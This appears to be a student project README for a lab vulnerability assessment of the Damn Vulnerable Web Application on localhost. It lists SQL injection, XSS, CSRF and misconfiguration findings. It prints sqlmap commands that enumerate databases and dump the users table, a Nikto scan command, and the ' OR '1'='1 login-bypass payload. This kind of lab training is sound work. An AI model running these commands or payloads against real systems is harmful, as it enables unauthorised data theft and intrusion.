# Web Application Security Testing (DVWA)

This project documents a hands-on vulnerability assessment of the **Damn Vulnerable Web Application (DVWA)** using industry-standard tools and manual testing methods.

---

## 📌 Project Overview
- **Project**: Vulnerability Assessment on DVWA  
- **Tools Used**: SQLMap, Nikto, Manual (Browser) Testing  
- **Environment**: Kali Linux 2025  
- **Prepared by**: Shreesha Anand Pujar  
- **LinkedIn**: [Shreesha Anand Pujar](https://www.linkedin.com/in/shreesha-anand-pujar-ba1b96369/)  
- **Date**: August 2025  
- **Task**: FutureInterns – Task 1  

---

## 📖 Detailed Guides & Documentation
Detailed vulnerability reports and walk-throughs can be found in the following documents:
- [SQL Injection Guide](SQL_Injection_Guide.md) - Manual injection, SQLMap automation, and database extraction.
- [XSS & CSRF Guide](XSS_and_CSRF_Guide.md) - Cross-Site Scripting, cookie disclosure, and Cross-Site Request Forgery password reset exploit.
- [Nikto Scan Analysis Guide](Nikto_Scan_Analysis.md) - Web server vulnerability scanning, findings explanation, and server hardening.
- [OWASP Top 10 Mapping](OWASP_mapping.md) - Mapping identified DVWA vulnerabilities to OWASP categories.

---

## 🧪 Vulnerabilities Identified
1. **SQL Injection** (manual + automated with SQLMap)
2. **Cross-Site Scripting (XSS)** – Reflected XSS + Cookie Disclosure
3. **Cross-Site Request Forgery (CSRF)** – Manual .html form
4. **Authentication Bypass** – `' OR '1'='1`
5. **Directory Listing & Server Misconfigurations** (Nikto)
6. **Apache Server Info Disclosure & PHP Shells** – via Nikto

---

## 🧰 Tools & Commands

### 🔸 SQLMap Automation
```bash
sqlmap -u "http://127.0.0.1/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
--cookie="security=low; PHPSESSID=62872aa381f5f24da77630834bef64d1" --batch --dbs

sqlmap -u "http://127.0.0.1/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
--cookie="security=low; PHPSESSID=62872aa381f5f24da77630834bef64d1" -D dvwa --tables

sqlmap -u "http://127.0.0.1/DVWA/vulnerabilities/sqli/?id=1&Submit=Submit" \
--cookie="security=low; PHPSESSID=62872aa381f5f24da77630834bef64d1" -D dvwa -T users --dump

🔸 Nikto Scan
nikto -h http://127.0.0.1 -o dvwa-nikto-report.html -Format html



